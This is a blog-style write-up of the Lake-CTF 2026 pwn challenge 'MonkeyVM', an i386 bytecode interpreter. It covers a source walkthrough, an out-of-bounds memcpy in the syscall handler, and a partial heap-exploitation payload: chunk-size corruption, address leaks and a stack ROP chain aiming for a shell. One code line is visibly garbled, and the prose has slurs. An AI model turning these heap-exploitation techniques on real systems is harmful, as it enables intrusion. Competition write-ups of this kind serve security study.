---
title: "[Lake-CTF 2026]-Pwn/MonkeyVM"
published: 2026-12-03
description: "Not now baby, I need to predict the future..."
tags: ["stack","VM"]
category: Interpreter
---

### Overview
~~NOTE:This writeup is incomplete TLDR: i was busy authoring challenges for x3ctf and after that comic-con so It'd be really helpful if you extend deadline, so that I can complete, this please consider this a humble request.~~



Around last week of Novemeber, the semester just finished, along with that me too, but then again I am an EE major, so Idek how to feel at this moment. I took a little break, and then started working on CSAW_ESC challenges, and then travelled to IITKanpur for presentation. Overall it was decent experience, my college's team grabbed 2 out of 3 podiums, and my team's(```yuridaisuki```) efforts got recognized and we got same prizepool as 3rd place. But it was very tiring, all of this, travelling in this cold weather.

Now after that I opened twitter for daily consumption of propaganda and ready to harass retarded-politicians and their goons, of my country (ofcourse from alt account), I saw some tweets.

First guy tweeted "We are very thrilled to get thrilled in LAKE CTF". Okay, maybe they qualified and went onsite for finals. Second guy below, a chad from habibi-land tweeted, "I never had this much thrill in solving ctf challenges, I was using pen-paper whole time" Okay Okay maybe they qualified too. Then third guy below, quoted the first guy and squirted his thrill all over my TL, and commented "I like this ```format```". Hmmm...

What is this format that chronically online person like me don't know? I can't be this busy in my studies or some goyim's competition. And Ofcourse my interest in ctf which got awakened for milliseconds, went away with me remembering that I have to author one more pwn challenge for ```x3ctf```.

One more day passed, Then again on twitter I saw the tweet from EPFL saying there is a open writeup competition for LakeCTF 2026, and what is the prize? ```A PAIR OF CAT EARS!!!!!!!```
And here I am writing this blog(ofcourse after cooking for x3ctf meow).
So some basic things about binary :)
```md
gef> checksec
----------------------------------------------------- Basic information
Canary                                  : Enabled (value: 0x85cdde00)
NX                                      : Enabled
PIE                                     : Enabled
RELRO                                   : Full RELRO
Fortify                                 : Found
--------------------------------------------------- Additional information
Static/Dynamic                          : Static-PIE
Symbol                                  : Found
Debuginfo                               : With debuginfo
CET SHSTK feature flag (via Ehdr)       : Not found
CET SHSTK status (via new arch_prctl IF): Unimplemented (kernel does not support; kernel supports it from 6.6)
CET SHSTK status (via procfs)           : Disabled (kernel supports but disabled)
CET SHSTK Lock status (via procfs)      : Disabled (kernel supports but no locked)
CET IBT feature flag (via Ehdr)         : Not found
CET IBT status                          : Unimplemented (at least kernel 6.6 does not support userspace IBT)
System ASLR                             : Disabled (randomize_va_space: 0)
GDB ASLR setting                        : Disabled (disable-randomization: on)
gef>

```
and
```md
chal: ELF 32-bit LSB pie executable, Intel 80386, version 1 (GNU/Linux), static-pie linked, BuildID[sha1]=dad14fa4825993cc4b31f2f07882d237a2247c73, for GNU/Linux 3.2.0, with debug_info, not stripped
```

### Source code


```c

int main(int argc, char **argv) {
  pid_t pid = -1;

  setbuf(stdin, NULL);
  setbuf(stdout, NULL);
  setbuf(stderr, NULL);

  printf("glibc %s (%s)\n", gnu_get_libc_version(), gnu_get_libc_release());

  message = mmap(NULL, sizeof *message, PROT_READ | PROT_WRITE,
                 MAP_SHARED | MAP_ANONYMOUS, -1, 0);

  if (message == MAP_FAILED) {
    perror("mmap");
    return EXIT_FAILURE;
  }

  pid = fork();

  if (pid < 0) {
    perror("fork");
    return EXIT_FAILURE;
  }

  if (pid) {
    return wait_data(pid);
  }

  printf("prog> ");

  read(STDIN_FILENO, prog, sizeof prog);

  disable_syscalls();

  process_prog();

  return EXIT_SUCCESS;
}

```
This is the main function of the source code, pretty self-explanatory ?
So first of all it does some religious buffering and then some debugging with printf, and ```mmap``` a chunk with the flag ```MAP_SHARED``` and ```MAP_ANONYMOUS```.
```md

       MAP_SHARED
              Share this mapping.  Updates to the mapping are visible to
              other processes mapping the same region, and (in the case
              of file-backed mappings) are carried through to the
              underlying file.  (To precisely control when updates are
              carried through to the underlying file requires the use of
              msync(2).)

       MAP_ANONYMOUS
              The mapping is not backed by any file; its contents are
              initialized to zero.  The fd argument is ignored; however,
              some implementations require fd to be -1 if MAP_ANONYMOUS
              (or MAP_ANON) is specified, and portable applications
              should ensure this.  The offset argument should be zero.
              Support for MAP_ANONYMOUS in conjunction with MAP_SHARED
              was added in Linux 2.4.


```
Above snippet is from mmap manpage

Then  the process is forked and the child process starts with prompting user to input in prog.
```c
ins_t prog[PROG_SIZE] = {0};

typedef struct {
  opcode_t op;
  operand_t a;
  operand_t b;
} ins_t;


```
Now prog is a zeroed-global buffer of size PROG_SIZE, and of type ```ins_t```.
```c

typedef enum {
  ADD = 0,
  SUB = 1,
  MUL = 2,
  MOV = 3,
  SYS = 4,
  XOR = 5,
  LSR = 6,
} opcode_t;

typedef struct {
  operand_type_t type;
  int32_t value;
} operand_t;

typedef enum { IMM = 0, REG = 1, MEM = 2 } operand_type_t;

```
Above is definition of ```opcode_t``` and ```operand_t```. For operant_type_t, we have three option: IMM(numerical value), REG(vm register) , and MEM(vm memory region which is referenced using [] in x86_64 bit.)

After taking input from the user, the next loc calls ```disable_syscall()```,
```c

void disable_syscalls() {
  uint8_t *user_dispatch_switch = NULL;

  user_dispatch_switch =
      mmap(NULL, USER_DISPATCH_SWITCH_SIZE, PROT_READ | PROT_WRITE,
           MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

  if (user_dispatch_switch == MAP_FAILED) {
    perror("mmap");
    exit(EXIT_FAILURE);
  }

  *user_dispatch_switch = SYSCALL_DISPATCH_FILTER_BLOCK;

  if (mprotect(user_dispatch_switch, USER_DISPATCH_SWITCH_SIZE, PROT_READ)) {
    perror("mprotect");
    exit(EXIT_FAILURE);
  }

  if (prctl(PR_SET_SYSCALL_USER_DISPATCH, PR_SYS_DISPATCH_ON, 0, 0,
            user_dispatch_switch)) {
    perror("prctl");
    exit(EXIT_FAILURE);
  }
}
```
In short, there is no syscall allowed.
and next we have ```process_prog()```.

```c

void process_prog() {
  state_t *state = NULL;
  sys_args_t sys_args;

  memcpy(sys_call_table, sys_call_defaults, sizeof sys_call_table);

  state = calloc(1, sizeof *state);

  if (!state) {
    DIE("calloc failed");
  }

  sys_args.sys_nb = BRK;
  sys_args.args[0].type = IMM;
  sys_args.args[0].value = DATA_MIN_SIZE;
  if (handle_brk(state, &sys_args) != DATA_MIN_SIZE) {
    DIE("init data fail!");
  }

  for (size_t pc = 0; pc < 0x100; ++pc) {
    process_ins(state, prog, pc);
  }
}

```
Now the process prog does something, like process the prog.
First of all definition of ```state_t``` and ```sys_args_t```.
```c

typedef struct {
  char *data;
  int32_t regs[N_REGS];
  size_t data_size;
} state_t;


typedef struct {
  uint32_t sys_nb;
  operand_t args[N_SYS_ARGS];
  int32_t out;
} sys_args_t;

```
So in ```state``` is of datatype ```state_t```, which has ```data``` pointer, regs array of size N_REGS and data_size.
and we can see the sys_args similarly have args array of type operand_t and of size N_SYS_ARGS, a sys_nb(syscall number) and one out(maybe to store the output).
After that some data copy to sys_Cal_Table(TODO)
After that, it allocates memory for ```state``` on heap and initializes the sys_args with syscall ```BRK``` and of type ```IMM``` and calls ```handle_brk(state, &sys_args)```.
Now the value of ```N_SYS_ARGS``` is 0x2 but currently only 0x0 is initialized.
```c

int handle_brk(state_t *state, sys_args_t *sys_args) {
  int32_t amount = sys_args->args[0].value;
  size_t data_size = state->data_size + amount;
  size_t tmp_data_size = data_size;
  char *data = NULL;

//skipped

```
Okay so it does something and allocate a ```data_size``` chunk, after checking the boundaries. I still don't know why ```tmp_data_size``` is used here. Now if there is already a ```state->data``` it frees that pointer. In this case, ```state->data``` is null. so after this it updates the allocated_chunk pointer to ```state->data``` and also ```data_size```.
If the state->data is not null, then it copies the value at state->data into new allocated_chunk and frees the state->data.


After this, process_ins is called with pc from 0x0 to 0x100.
```c
  state_t *state = NULL;
  //pc from 0x0 to 0x100
  //prog is input
  //state is initally nulled but after the handle_brk

  //state->data = data;
//  state->data_size = data_size;


    process_ins(state, prog, pc);

```
```c

void process_ins(state_t *state, ins_t *prog, int32_t pc) {
  int32_t *a = NULL;
  char *brk = NULL;
  int16_t brk_amount = 0;
  ins_t *ins = NULL;

  ins = &prog[pc];

  a = get_operand_addr (state, &ins->a); // can be the vuln/ a can't be IMM

  if (!a) {
    DIE("null deref");
  }

  switch (ins->op) {
  case ADD:
    *a += get_operand_value(state, &ins->b);
    break;
  case SUB:
    *a -= get_operand_value(state, &ins->b);
    break;
  case MUL:
    *a *= get_operand_value(state, &ins->b);
    break;
  case MOV:
    *a = get_operand_value (state, &ins->b); // is there  bound check ? idtso
    break;
  case XOR:
    *a ^= get_operand_value(state, &ins->b);
    break;
  case LSR:
    *a >>= ABORT = 1, BRK = 45(state, &ins->b);
    break;
  case SYS:
    handle_sys(state, &ins->a, &ins->b);
    break;
  default:
    DIE("invalid opcode");
    break;
  }
}

```
if the operand type is REG, then state->regs[idx] and if it's MEM then data pointer(one allocated initally by handle_brk).
Okay now it's time for ```handle_sys``` analysis.
```c
void handle_sys(state_t *state, operand_t *a, operand_t *b) {
  sys_args_t sys_args = {0};
  void *a_addr = NULL;
  sys_call_f f;

  a_addr = get_operand_addr (state, a); // no null byte deref check

  memcpy(&sys_args, a_addr, sizeof sys_args);

  if (!valid_sys_nb(sys_args.sys_nb)) {
    DIE("unexpected syscall number");
  }

  f = sys_call_table[sys_args.sys_nb];

  if (!cfi(state, f)) {
    DIE("unexpected syscall handler");
  }

  sys_args.out = f (state, &sys_args);         // no check here
  memcpy (a_addr, &sys_args, sizeof sys_args); // what if the size of sys_args
                                               // is less than size of a_addr.
}
```
After seeing this code, I sighed and looked at the fan above in my room, as the ~~day~~night had arrived, where  I no longer needed to rely on chatbots for hunting the bugs, or was it just an affirmative-cope of my shitty code writing skills, only me at that moment knew.
Looking at the both ```memcpy```, it's pretty clear that there is an OOB. and the only problem left is how to trigger and exploit it?.
After this breakthrought whoo lsgo;
I looked at my hb beside me, my greenish-brown eyes lay hold on his brownish-black eyes, and then we hoo-- no nonothing like this happend. This is not SMUT.
i lost concentration and slept.

now the second interesting syscall is ```handle_abort```, so it should abort right ?
So idt it can be used for exploitation purpose.

### Exploitation

FUTURE: Oooof, what a challenge, must say, either I have skill issue or this challenge is just straight-up hard, was on the verge of crying!

Took too long to exploit, and almost felt-like kwisatchz-haderach seeing all the most probable future and only one path leads to RCE lmao.
As this program is of 400 loc, I mean I can't say that I was able to digest this fully. But for exploiting this long program, we only need to know where is ```malloc``` and ```free```, but this challenge is kinda good so we need to know where is ```memset``` and ```memcpy```.

As ASLR is enabled, so we need leak. Now we need ```vdso```,```elf```,```stack``` and ```heap``` leak.
And for debugging, made this helper script, and connected gdb with child process.
NOTE: libc is pretty old, so I gotta bang my head so that it can work. Initially, I wanted to raw dog memory in my head, but failed miserably. Just to negate confusion, meaning libc leak =elf leak.


```python
from pwn import *
from pwnlib.util.proc import children
import os

context.binary = ELF("./chal")
context.log_level = "debug"
context.gdb_binary = 'gdb-multiarch'
# pwntools otherwise leaves GDB's init-file choice implicit. Load the GEF
# configuration explicitly so its `vis` and `vmmap` commands exist in attach.
context.gdbinit = os.path.expanduser("~/.gdbinit")
io = process("./chal")

io.recvuntil(b"prog> ")

child_pid = children(io.pid)[0]

log.info(f"Parent PID: {io.pid}")
log.info(f"Child PID: {child_pid}")

gdb.attach(child_pid, gdbscript="""
    set architecture i386
    set pagination off
    gef config libc.assume_version (2,29)
    vmmap -n
    # b process_prog
    b *process_ins+0x9f
    # break *handle_brk+304
    # b handle_sys

""")



ABORT = 1
BRK = 45

ADD = 0
SUB = 1
MUL = 2
MOV = 3
SYS = 4
XOR = 5
LSR = 6


IMM = 0
REG = 1#inside state
MEM = 2#pointer inside state

# SYS  = [ABORT,BRK]
# OPCODE = [ADD,SUB,MUL,MOV,SYS,XOR,LSR]
# TYPE = [IMM,REG,MEM]


def add(a_type,a_value,b_type,b_value):
    return p32(ADD)+p32(a_type)+p32(a_value)+p32(b_type)+p32(b_value)#20 bytes

def mov(a_type,a_value,b_type,b_value):
    return p32(MOV)+p32(a_type)+p32(a_value)+p32(b_type)+pack(b_value)

def brk(a_type,a_value,b_type,b_value):
    return p32(SYS)+p32(a_type)+p32(a_value)+p32(b_type)+p32(b_value)
#a->address
#b->idk maybe for storing output

def sub(a_type,a_value,b_type,b_value):
    return p32(SUB)+p32(a_type)+p32(a_value)+p32(b_type)+pack(b_value)

def abort(a_type,a_value,b_type,b_value):
    return p32(SYS)+p32(a_type)+p32(a_value)+p32(b_type)+p32(b_value)



def invalid(a_type,a_value,b_type,b_value):
    return p32(0x10)+p32(a_type)+p32(a_value)+p32(b_type)+p32(b_value)



```
```gef``` helped me in seeing all the memory structure for ```structs(ptype/o)``` command, and after that I made all this helper script.

So we need to know what primtive we have before we can go exploiting.
![TLS](../../assets/images/pic1.png "tls")


```c

  sys_args.out = f (state, &sys_args);         // no check here
  memcpy (a_addr, &sys_args, sizeof sys_args); // what if the size of sys_args
                                               // is less than size of a_addr.
}
```
This line in ```handle_sys``` is pretty much discussed.
```c

  if (operand->type == MEM && state->data &&
      state->data_size >= sizeof(int32_t) &&
      idx <= state->data_size - sizeof(int32_t)) {
    return (int32_t *)&state->data[idx];
  }
```
See this line in ```get_operand_addr```, the ```idx``` is getting checked for only ```sizeof(int32_t)``` bytes, but in ```memcpy```, third argument is ```sizeof sys_args```, which is of 0x24 bytes.

As f here is ```handle_brk```(we ignore other one), the output can be used to overwrite ```size``` of next chunk.
So if size can be corrupted, and libc is 2.29(no safe linking) we can get overlapping chunk and from there, UAF.

```c
int handle_brk(state_t *state, sys_args_t *sys_args) {
  int32_t amount = sys_args->args[0].value;
  size_t data_size = state->data_size + amount;
  size_t tmp_data_size = data_size;
  char *data = NULL;

  if (data_size > DATA_MAX_SIZE) {
    amount -= (data_size - DATA_MAX_SIZE);
    data_size = DATA_MAX_SIZE;
  }

  if (data_size < DATA_MIN_SIZE) {
    state->data = NULL;
    state->data_size = 0;
    return 0;
  }

  if (data_size <= state->data_size) {
    state->data_size = data_size;
    return amount; // weird behaviour cuz why its returning negative value
  }

  data = malloc(data_size);
  memset (data, 0, data_size); // allocate new buffer and null them
                               // but 8 bytes uninitialized data hopebait

  if (!data) {
    DIE("malloc failed");
    return 0;
  }

  if (state->data) {
      memcpy (data, state->data,
              state->data_size); // ouch no vuln //on a second thought there is
                                 // a vuln what if state->data_size>data_size
                                 // but noooooooo
      free (state->data);
  }

  state->data = data;
  state->data_size = data_size;
  return amount;
}

```
This function is beauty on its own, the way it is written, my heart-under-blade.
![TLS](../../assets/images/pic2.png "tls")

I'll explain it loosely. So whenever there is a ```data``` chunk ```malloced``` of ```data_size```, this ```data``` pointer in ```struct state``` is updated but see when this is updated in handle_brk, at the last. And data_size is updated too.

Before that ```memset``` zeroes the ```data``` and memcpy copies old data to new data chunk. After that old pointer is freed, only if there is no NULL.
And ofcourse we control the data_size, But the idx is not so loosely bound, so don't get BIG OOB.
So this is all we got, we can change next chunk size.

```python


payload = mov(REG,0x0,IMM,0x10)
payload+=add(REG,0x0,IMM,0x10)


payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,0x1e0)
payload+=brk(REG,0x1,REG,0x4)




payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,0x21)
payload+=brk(REG,0x1,REG,0x4)



payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,0x10)
payload+=brk(REG,0x1,REG,0x4)


payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,0x1)
payload+=brk(REG,0x1,REG,0x4)



payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,0x10)
payload+=brk(REG,0x1,REG,0x4)


payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,0x1)
payload+=brk(REG,0x1,REG,0x4)


```
![TLS](../../assets/images/pic3.png "tls")

so First I setup some chunk.
![TLS](../../assets/images/pic4.png "tls")

The ```0x411 size``` chunk is ```state``` struct.
My plan is to corrupt the size of chunk below 0x21 size, to fake_size.
```python


payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,-0x223)
payload+=brk(REG,0x1,REG,0x4)


payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,0x1)
payload+=brk(REG,0x1,REG,0x4)
# #okay here we malloced the 0x21 size chunk

```

```python
payload+=mov(MEM,0x8,IMM,BRK)
payload+=mov(MEM,0x8+0x4,IMM,IMM)
payload+=mov(MEM,0x8+0x8,IMM,0x240)
payload+=brk(MEM,0x8,REG,0x4)

```
Now the size 0x201 will be overwritten by size 0x240. But the free list still sees the size as 0x200.
SO to get this 0x240 chunk into free list, we malloc 0x200 chunk and then malloc another chunk, so that it will be freed and will go into 0x240 sized free list.
![TLS](../../assets/images/pic5.png "tls")


```python

payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,-0x70)
payload+=brk(REG,0x1,REG,0x4)



payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,0x8)
payload+=brk(REG,0x1,REG,0x4)


payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,0x28)
payload+=brk(REG,0x1,REG,0x4)

payload+=mov(MEM,0x1fc,IMM,0x221)

#plus the size
#malloc free back and forth to get fake size chunk into free list


payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,0x20)
payload+=brk(REG,0x1,REG,0x4)
#okay we made it

```

![TLS](../../assets/images/pic6.png "tls")

So after reducing the (allocated)size to ```0x220```, we malloced the below the ```fake_size``` chunk and then when we increase the size again the fake size chunk which was in fake size free list, gets allocated, but guess what that chunk is not the real-sized so we get some overlapping chunks.
And as previous chunk is freed, and which is in the allocated chunk we get the heap leak pretty easily.

After the heap leak, we need elf, stack and vdso leak.
So the real dilemma arrived to me here, for elf leak we need 0x420 sized chunk, and as stack and vdso pointers were above the ```state``` chunk and ```data_size``` can't be negative, so for that I need to control the data pointer.
But If I allocated 0x420 chunk, that will be allocated below.
So I went to allocate chunk between the BIGASS state, so that I can control the ```state->data_size```, and get the libc leak.

```python


payload+= mov(REG,0x30,MEM,0x204)
payload+=mov(MEM,0x1fc,IMM,0x231)

#change the size to 0x231


payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,-0x21)
payload+=brk(REG,0x1,REG,0x4)


payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,0x1)
payload+=brk(REG,0x1,REG,0x4)
#insert into free list by mallocing huehue


payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,0x20)
payload+=brk(REG,0x1,REG,0x4)

#we can now change one pointer and get 0x230 chunk size on state

#add in the pointer

#oh fuck forgot about a libc pointer
#okay i turn now good luck everybody


# gef> p *state
# $7 = {
#   data = 0x5836b720 "",
#   regs = {
#     [0x0] = 0x20,
#     [0x1] = 0x2d,
#     [0x2] = 0x0,
#     [0x3] = 0x20,
#     [0x4] = 0x0,
#     [0x5] = 0x0,
#     [0x6] = 0x1,
#     [0x7] = 0x0 <repeats 41 times>,
#     [0x30] = 0x5836ad50,
#     [0x31] = 0x0 <repeats 207 times>
#   },
#   data_size = 0x239
# }
# gef>
```


As you can see in previous image, The 0x230 sized chunk did not have any fd pointer, so we really did not control any allocations, but then I allocated some chunk and repeated the process so that we get the 0x240 sized chunk with fd of 0x230 sized chunk in control. And after that we get 0x230 sized chunk free with on the top of free list so we get one heap chunk allocation under our control.


![TLS](../../assets/images/pic7.png "tls")

```python


payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,0x240)
payload+=brk(REG,0x1,REG,0x4)


payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,-0x150)#so that consolidation does not happen with wilderness
payload+=brk(REG,0x1,REG,0x4)

payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,0x1)
payload+=brk(REG,0x1,REG,0x4)




payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,-0x100)
payload+=brk(REG,0x1,REG,0x4)


payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,0x10)
payload+=brk(REG,0x1,REG,0x4)


#fix the size so that free doen't crash
#idk why randomly bins go brrr

#do arithmetic
#see if reg[0x30] is safe
#do heap base
#need sub

#only allocate there where we control the size field so that free doesn't pose a problem

#time for libc leak increase the data size


payload+=sub(MEM,0x200,IMM,0x8a0)
#now malloc in between state to control



payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,-0x12)
payload+=brk(REG,0x1,REG,0x4)




payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,0x1)
payload+=brk(REG,0x1,REG,0x4)



payload+=mov(REG,0x1,IMM,BRK)
payload+=mov(REG,0x2,IMM,IMM)
payload+=mov(REG,0x3,IMM,0x1)
payload+=brk(REG,0x1,REG,0x4)

#change state->data_size
payload+=mov(MEM,0x224,IMM,0x20000)

#mov libc to reg
payload+=mov(REG,0x2f,MEM,0x11b0)
payload+=mov(REG,0x76,IMM,0x231)
```

![TLS](../../assets/images/pic8.png "tls")

so we have increased the data_size, and leaked the libc(elf).
After this we need to get stack and vdso, but both are above struct, and we need to control the data pointer, but we can't directly allocate above state and then change the data pointer. The real problem comes here, ```free```. If we change the pointer of ```state->data``` to some pointer which points to vdso, we can get the ```leak```, but then we need to control the state->data again for rop chain. So we need one arb read and one arb write.

Now here comes beautiful ```handle_brk``` code, if the state->data is nulled, it will not free, and when it is nulled? After ```malloc & memset```. So after changing pointer to arb-read, we have to malloc the ```state``` struct so that we can avoid free shit. As the update code for data and data_size is at last, no matter what shitfuckery we do using malloc and free, data and data_size can be predicted very easily.

POLISH:
And to get stack and vdso leak,
![TLS](../../assets/images/heapstack.png "tls")


So My plan was to allocate above the state by controlling fd pointer of 0x240 chunk below the 0x21 (and state chunk).
![TLS](../../assets/images/pic12.png "tls")
![TLS](../../assets/images/pic13.png "tls")


```python

#fake size so that free doesn't crash and next we need to control state->data
#230 will be good to go

#change the pointer with register and then malloc above the state->data
#from there change the pointer one time and get both vdso and stack leak

payload+=sub(MEM,0x250,IMM,0x1120)
payload+=mov(MEM,0x224,IMM,0x231)

#we also have to fix the state->data_size :(
payload+=mov(REG,0x8,IMM,BRK)
payload+=mov(REG,0x9,IMM,IMM)
payload+=mov(REG,0xa,IMM,0x7)
payload+=brk(REG,0x8,REG,0x4)



payload+=mov(REG,0x8,IMM,BRK)
payload+=mov(REG,0x9,IMM,IMM)
payload+=mov(REG,0xa,IMM,0x1)
payload+=brk(REG,0x8,REG,0x4)
#this should allocate above state->data
#plant any size upon state

#predict the future

#0x70 bytes would be great



#chnage the register to malloc on

#we have to free the state chunk first


#malloc in between state chunk with  size 0x231 and change the pointer so it can free state chunk


payload+=mov(MEM,0x22c,IMM,0x71)
payload+=add(MEM,0x230,IMM,0x230)



#do not allocate between the chunk
#allocate above the chunk so that state->data can be controlled
#change the pointer using register


payload+=sub(REG,0x77,IMM,0x848)

#now if we malloc 0x228 one time we will get in between state chunk and state chunk will be freed
#now again if we malloc 0x228+0x1 we will  get above state chunk and state->data will be zeroed and no free this time
#but state->data will be our above malloced chunk
# we can change that to get vdso and stack leak
#then malloc 0x70 chunk to get arb write one time



payload+=mov(REG,0xa,IMM,-0x12)
payload+=brk(REG,0x8,REG,0x4)


payload+=mov(REG,0xa,IMM,0x1)
payload+=brk(REG,0x8,REG,0x4)


payload+=mov(REG,0xa,IMM,0x1)
payload+=brk(REG,0x8,REG,0x4)

#malloc above the state chunk

#now change state->data to point to get leak

payload+=sub(MEM,0x218,IMM,0x888)
payload+= mov(REG,0x31,MEM,0x0)#vdso
payload+=mov(REG,0x32,MEM,0x70)#stack
```

![TLS](../../assets/images/pic9.png "tls")

This is the memory mapping of state, to get the 0x70 chunk of state(fake size one), we have to jump back and forth, and for that I used the chunk which was used for corrupting data_size for libc leak, as I can control the UAF using register.

![TLS](../../assets/images/pic10.png "tls")

After this we got all the leak, now as we already had the ```state``` in 0x70 free list, we change the size to 0x70 and allocate that chunk. After memset, free will not be triggered, and state->data will point to itself. We can use that to arbitary write on stack.
Now after that I got stuck where to write rop chain, like parent process exit address, or somewhere else. I tried first one, but somehow in gdb of both process ```stack``` were mapped at different ```virtual``` address. IDK why?,(TODOFORME: find why).

As there is no syscall allowed, we need to use ```int 0x80``` from vdso, so that we can get shell.

Now I increased the instruction  count to 0x100,so that ```process_prog``` can return and we get shell yay:)
![TLS](../../assets/images/pic11.png "tls")


The attachment and script: [here](https://github.com/el-s1na/CTF-Scripts/blob/main/LAKE-CTF/MonkeyVM/monkeyvm/exploit.py)


### Update
~~I just found out that stack leak is not stable. Well that's pretty easy to fix, either brute 12 bits or change the fake size(0x70) to some big value so that vdso and stack leak can be taken under once, otherwise it will be clusterfuck once again. Even better option is to check other pointers too where vdso and stack are close. Once again, I ain't doing shit now, fuxk the challenge.~~


Now to torture myself, I'll try to exploit this with libc2.35(bruteforce is always there for me, even though server is not).
### Update the update
Bro there is ```LSR``` instruction. Sources tell me stack leak is stable please god. it's real this time.

### Update the updated update
2 days later:

Nah it's working fine. I hallucinated.
But it's not working on localhost server. ugh what a pain, must be the stack leak. Now I need to setup the gdb in docker to push it ugh what a pain
TODO for future me: make it work in docker. maybe we can print using handle abort to know which leaks are not base leaks(0x000 in the end), or but what if there's some diff offset for gadgets? Then I'd have to setup the docker, but for that i need to remove jail idk infra. Hmmmmmmmmm....

![TLS](../../assets/images/asrlenabled.png "tls")

### Updte the update which updated the update
Author just pushed their solve script, and I think I can yoink the template for debugging in docker. why do I feel like the vdso i am using is not  the challenge's intended one but my pc's?

At one directory my solve script is working, and at another it is not. idk what's going on? Okay somehow the heap layout diffed by 0x10 bytes. After fixing it works. But still doesn't work in docker. Lemme fix that real quick
Okay my exploit is correct, I just need to delta the 0x20 bytes from the heap offset and it worked in docker. Author kinda bruteforced the ASLR, smort~
Still I think there must be some other exploit, which I am excited to see!!

![remote](../../assets/images/asrlenabled.png "remote")
The attachment and script: [here](https://github.com/el-s1na/CTF-Scripts/blob/main/LAKE-CTF/MonkeyVM/monkeyvm/remote.py)



### Aftermath
Honestly It was pretty cool challenge, I am pretty tired from getting ragebaited by this challenge, So I can't explain properly but my solve scripts has all the comments you need.



### References
I'll update this later. I have some work. sorry
